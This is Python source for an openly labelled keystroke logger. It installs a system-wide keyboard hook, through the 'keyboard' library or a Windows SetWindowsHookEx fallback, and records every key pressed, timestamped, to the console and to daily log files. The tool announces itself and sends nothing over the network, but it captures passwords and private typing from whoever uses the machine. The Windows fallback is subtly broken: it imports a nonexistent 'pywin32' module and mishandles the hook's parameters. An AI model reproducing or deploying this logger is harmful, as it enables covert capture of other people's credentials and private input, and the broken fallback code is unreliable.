#!/usr/bin/env python3
"""
Keystroke Logger v0.1
Captures all keystrokes and prints them to stdout with timestamps.
Flushes to a daily log file every 60 seconds.
"""

import atexit
import signal
import sys
import threading
from datetime import datetime, timedelta
from pathlib import Path

# Buffer for keystrokes before flushing to disk
log_buffer: list[str] = []
buffer_lock = threading.Lock()

# Path to logs directory
LOGS_DIR = Path(__file__).parent / "logs"
FLUSH_INTERVAL = 60  # seconds


def get_log_path() -> Path:
    """Get the path to today's log file."""
    today = datetime.now().strftime("%Y-%m-%d")
    return LOGS_DIR / f"{today}.log"


def format_keystroke(event) -> str:
    """Format a keystroke event for output."""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    key_name = event.name
    
    # Handle special characters
    if key_name == "space":
        key_name = " "
    elif key_name == "enter":
        key_name = "\n"
    elif key_name == "tab":
        key_name = "\t"
    elif len(key_name) > 1:
        key_name = f"<{key_name}>"
    
    return f"{timestamp} KEY: {key_name}"


def flush_buffer():
    """Flush the log buffer to disk."""
    global log_buffer
    
    with buffer_lock:
        if not log_buffer:
            return
        
        log_path = get_log_path()
        LOGS_DIR.mkdir(parents=True, exist_ok=True)
        
        with open(log_path, "a", encoding="utf-8") as f:
            for line in log_buffer:
                f.write(line + "\n")
        
        log_buffer.clear()


def flush_periodically():
    """Background thread to flush buffer every FLUSH_INTERVAL seconds."""
    while True:
        threading.Event().wait(FLUSH_INTERVAL)
        flush_buffer()


def cleanup():
    """Cleanup handler for graceful exit."""
    print("\n[Logger] Flushing remaining logs and exiting...")
    flush_buffer()
    print("[Logger] Done.")


def signal_handler(signum, frame):
    """Handle interrupt signals."""
    cleanup()
    sys.exit(0)


def main():
    """Main entry point."""
    # Setup signal handlers for clean exit
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    atexit.register(cleanup)
    
    # Ensure logs directory exists
    LOGS_DIR.mkdir(parents=True, exist_ok=True)
    
    print("[Logger] Starting keystroke logger...")
    print(f"[Logger] Log file: {get_log_path()}")
    print("[Logger] Press Ctrl+C to stop.")
    print("-" * 50)
    
    # Start background flush thread
    flush_thread = threading.Thread(target=flush_periodically, daemon=True)
    flush_thread.start()
    
    try:
        import keyboard
        
        def on_keypress(event):
            """Handle keypress events."""
            formatted = format_keystroke(event)
            print(formatted, flush=True)
            
            with buffer_lock:
                log_buffer.append(formatted)
        
        keyboard.on_press(on_keypress)
        keyboard.wait()
        
    except ImportError:
        # Fallback to pywin32 if keyboard library not available
        print("[Logger] keyboard library not found, attempting pywin32 fallback...")
        
        try:
            import pywin32
            
            from ctypes import windll, CFUNCTYPE, POINTER, c_int, c_void_p, Structure, Union
            from ctypes.wintypes import UINT, WPARAM, LPARAM, DWORD, HHOOK, MSG
            
            WM_KEYDOWN = 0x0100
            WM_SYSKEYDOWN = 0x0104
            
            # Virtual key code to name mapping
            vk_names = {
                0x08: "backspace", 0x09: "tab", 0x0D: "enter", 0x10: "shift",
                0x11: "ctrl", 0x12: "alt", 0x14: "caps_lock", 0x1B: "esc",
                0x20: "space", 0x21: "page_up", 0x22: "page_down", 0x23: "end",
                0x24: "home", 0x25: "left", 0x26: "up", 0x27: "right",
                0x28: "down", 0x2E: "delete", 0x30: "0", 0x31: "1",
                0x32: "2", 0x33: "3", 0x34: "4", 0x35: "5", 0x36: "6",
                0x37: "7", 0x38: "8", 0x39: "9", 0x41: "a", 0x42: "b",
                0x43: "c", 0x44: "d", 0x45: "e", 0x46: "f", 0x47: "g",
                0x48: "h", 0x49: "i", 0x4A: "j", 0x4B: "k", 0x4C: "l",
                0x4D: "m", 0x4E: "n", 0x4F: "o", 0x50: "p", 0x51: "q",
                0x52: "r", 0x53: "s", 0x54: "t", 0x55: "u", 0x56: "v",
                0x57: "w", 0x58: "x", 0x59: "y", 0x5A: "z",
            }
            
            user32 = windll.user32
            
            def low_level_keyboard_proc(nCode, wParam, lParam) -> int:
                if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
                    vk_code = lParam[0]
                    key_name = vk_names.get(vk_code, f"vk_{vk_code}")
                    
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    formatted = f"{timestamp} KEY: {key_name}"
                    print(formatted, flush=True)
                    
                    with buffer_lock:
                        log_buffer.append(formatted)
                
                return user32.CallNextHookEx(None, nCode, wParam, lParam)
            
            # Type definitions for ctypes
            HOOKPROC = CFUNCTYPE(c_int, c_int, WPARAM, LPARAM)
            
            # Install keyboard hook
            hook_id = user32.SetWindowsHookExW(
                13,  # WH_KEYBOARD_LL
                HOOKPROC(low_level_keyboard_proc),
                windll.kernel32.GetModuleHandleW(None),
                0
            )
            
            if not hook_id:
                print("[Logger] Failed to install keyboard hook!")
                return
            
            print("[Logger] Keyboard hook installed successfully.")
            
            # Message loop
            msg = MSG()
            while user32.GetMessageW(msg, None, 0, 0):
                user32.TranslateMessage(msg)
                user32.DispatchMessageW(msg)
            
            # Cleanup
            user32.UnhookWindowsHookEx(hook_id)
            
        except ImportError:
            print("[Logger] ERROR: Neither 'keyboard' nor 'pywin32' is available.")
            print("[Logger] Please install one of them: pip install keyboard pywin32")
            sys.exit(1)


if __name__ == "__main__":
    main()
